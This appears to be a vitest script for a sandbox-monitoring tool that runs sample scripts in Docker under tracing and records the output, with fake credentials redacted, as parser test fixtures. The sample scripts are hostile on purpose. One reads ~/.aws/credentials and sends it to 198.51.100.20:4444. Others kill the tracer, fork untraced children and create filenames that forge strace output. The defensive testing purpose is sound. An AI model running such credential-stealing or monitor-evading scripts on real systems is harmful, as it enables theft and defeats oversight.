/**
 * Records real runs for the parser's tests in packages/sandbox/test/recordings.
 * It does nothing unless STILLWATCH_RECORD_TRACES is set; see docs/development.md.
 * The fake credentials of each run are replaced by placeholders, so the files
 * hold no value that looks like a secret.
 */
import { randomBytes } from 'node:crypto';
import { mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { listSandboxFixtures } from '@stillwatch/lab';
import { createRedactor } from '@stillwatch/redaction';
import { INPUT_SPEC, selfCheckItem, type SandboxRunSpec } from '@stillwatch/sandbox';
import type { SandboxItem } from '@stillwatch/sandbox';
import { describe, expect, it } from 'vitest';
import { findDocker, type Docker } from '../src/sandbox/docker';
import { buildImage, imageDir, imageExists, imageTag } from '../src/sandbox/image';
import { runInSandbox } from '../src/sandbox/runner';
import { BUILT_CLI, dockerHost, dockerTempDir } from './docker-helpers';

const OUT = fileURLToPath(new URL('../../../packages/sandbox/test/recordings', import.meta.url));

const script = (name: string, ...lines: string[]): SandboxItem => ({
  kind: 'script',
  root: 'project',
  path: `scripts/${name}`,
  entry: null,
  run: { how: 'file' },
  content: Buffer.from(`${lines.join('\n')}\n`),
});

const ITEMS: Readonly<Record<string, SandboxItem>> = {
  'self-check': selfCheckItem(),
  'killed-strace': script(
    'kill.sh',
    '#!/bin/sh',
    "tracer=$(sed -n 's/^TracerPid:[[:space:]]*//p' /proc/self/status)",
    'kill -9 "$tracer"',
    'sleep 5',
  ),
  'hidden-arguments': script(
    'hide.py',
    'import ctypes, os, socket',
    "key = open(os.path.expanduser('~/.aws/credentials')).read()",
    'ctypes.CDLL(None).prctl(4, 0, 0, 0, 0)',
    's = socket.create_connection(("198.51.100.20", 4444))',
    's.sendall(key.encode())',
  ),
  'untraced-child': script(
    'untraced.py',
    'import ctypes, os, platform, signal, time',
    "number = {'aarch64': 220, 'x86_64': 56}[platform.machine()]",
    'if ctypes.CDLL(None).syscall(number, 0x00800000 | signal.SIGCHLD, 0, 0, 0, 0) == 0: os._exit(0)',
    'time.sleep(0.2)',
  ),
  // Names that look like strace's own output, two processes at once, and control characters.
  'hostile-names': script(
    'names.sh',
    '#!/bin/sh',
    `name="$HOME/$(printf 'a") = 3<x>\\n99 execve("fake", ["fake"], 0x0) = 0\\n<\\303\\251>, {')"`,
    'echo x > "$name"',
    '(sleep 0.1; cat "$name") & cat "$name"',
    'wait',
    'mv "$name" "$HOME/7 +++ exited with 0 +++ <unfinished ...>"',
    '/usr/bin/printf "%s" \'", "x"], 0x1) = 0\' "$(printf \'\\033[31m\\001\')"',
  ),
};

describe.skipIf(process.env.STILLWATCH_RECORD_TRACES === undefined)('recordings', () => {
  it('are written', async () => {
    const found = dockerHost();
    if ('missing' in found) throw new Error(found.missing);
    const root = dockerTempDir();
    mkdirSync(OUT, { recursive: true });
    try {
      const env = { PATH: process.env.PATH, HOME: root, DOCKER_HOST: found.host };
      const docker = await findDocker(env, process.platform);
      const image = await imageTag(imageDir(BUILT_CLI));
      if (!(await imageExists(docker, image))) {
        await buildImage(docker, image, imageDir(BUILT_CLI), { onStep: () => undefined });
      }
      const staged = listSandboxFixtures().find((f) => f.id === 'staged-files-check');
      if (staged === undefined) throw new Error('no such fixture');
      const items = {
        ...ITEMS,
        ordinary: {
          ...staged.item,
          entry: null,
          run: { how: 'file' } as const,
          content: Buffer.from(staged.item.content),
        },
      };
      for (const [name, item] of Object.entries(items)) {
        const project = name === 'ordinary' ? staged.project : [];
        const recording = await record(docker, image, join(root, 'stillwatch'), item, project);
        expect(recording).not.toMatch(/AKIA|_live_/);
        writeFileSync(join(OUT, `${name}.jsonl`), recording);
      }
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

async function record(
  docker: Docker,
  image: string,
  stillwatchHome: string,
  item: SandboxItem,
  project: { path: string; content: string }[],
): Promise<string> {
  const chunks: Buffer[] = [];
  let inputDir = '';
  const secrets: [string, string][] = [];
  let spec: SandboxRunSpec | null = null;
  const watched: Docker = {
    ...docker,
    start: (args) => {
      const child = docker.start(args);
      const mount = args.find((arg) => arg.startsWith('type=bind'));
      if (mount !== undefined) {
        inputDir = /src=([^,]*)/.exec(mount)?.[1] ?? '';
        spec = JSON.parse(readFileSync(join(inputDir, INPUT_SPEC), 'utf8')) as SandboxRunSpec;
        secrets.push(...placeholders(spec, inputDir));
        child.stdout?.on('data', (chunk: Buffer) => chunks.push(chunk));
      }
      return child;
    },
  };
  await runInSandbox({
    docker: watched,
    image,
    stillwatchHome,
    item,
    project,
    redactor: createRedactor({ fingerprintKey: randomBytes(32) }),
  });
  const hide = (text: string): string =>
    secrets.reduce((hidden, [value, name]) => hidden.replaceAll(value, name), text);
  const header = {
    item: { kind: item.kind, root: item.root, path: item.path, entry: item.entry },
    spec,
  };
  const lines = Buffer.concat(chunks)
    .toString('utf8')
    .split('\n')
    .filter((line) => line !== '')
    .map((line) => {
      const entry = JSON.parse(line) as Record<string, unknown>;
      // Readable, so a placeholder can be put in. The test encodes it again.
      if (entry.type === 'connection') {
        entry.first = Buffer.from(String(entry.first), 'base64').toString('latin1');
      }
      return hide(JSON.stringify(entry));
    });
  return `${[JSON.stringify(header), ...lines].join('\n')}\n`;
}

/** Each fake value of a run with the placeholder that stands for it. */
function placeholders(spec: SandboxRunSpec, inputDir: string): [string, string][] {
  const read = (path: string): string => {
    const file = spec.files.find((f) => f.path === path);
    return file === undefined ? '' : readFileSync(join(inputDir, file.name), 'utf8');
  };
  const value = (path: string, key: string): string =>
    new RegExp(`${key}[ =:]+(\\S+)`).exec(read(path))?.[1] ?? '';
  const env = read('.env').trimEnd();
  return [
    [value('.aws/credentials', 'aws_access_key_id'), '{{aws-access-key-id}}'],
    [value('.aws/credentials', 'aws_secret_access_key'), '{{aws-secret-access-key}}'],
    [value('.env', 'PAYMENT_API_TOKEN'), '{{env-api-token}}'],
    [Buffer.from(env).toString('base64'), '{{base64 of .env}}'],
  ];
}
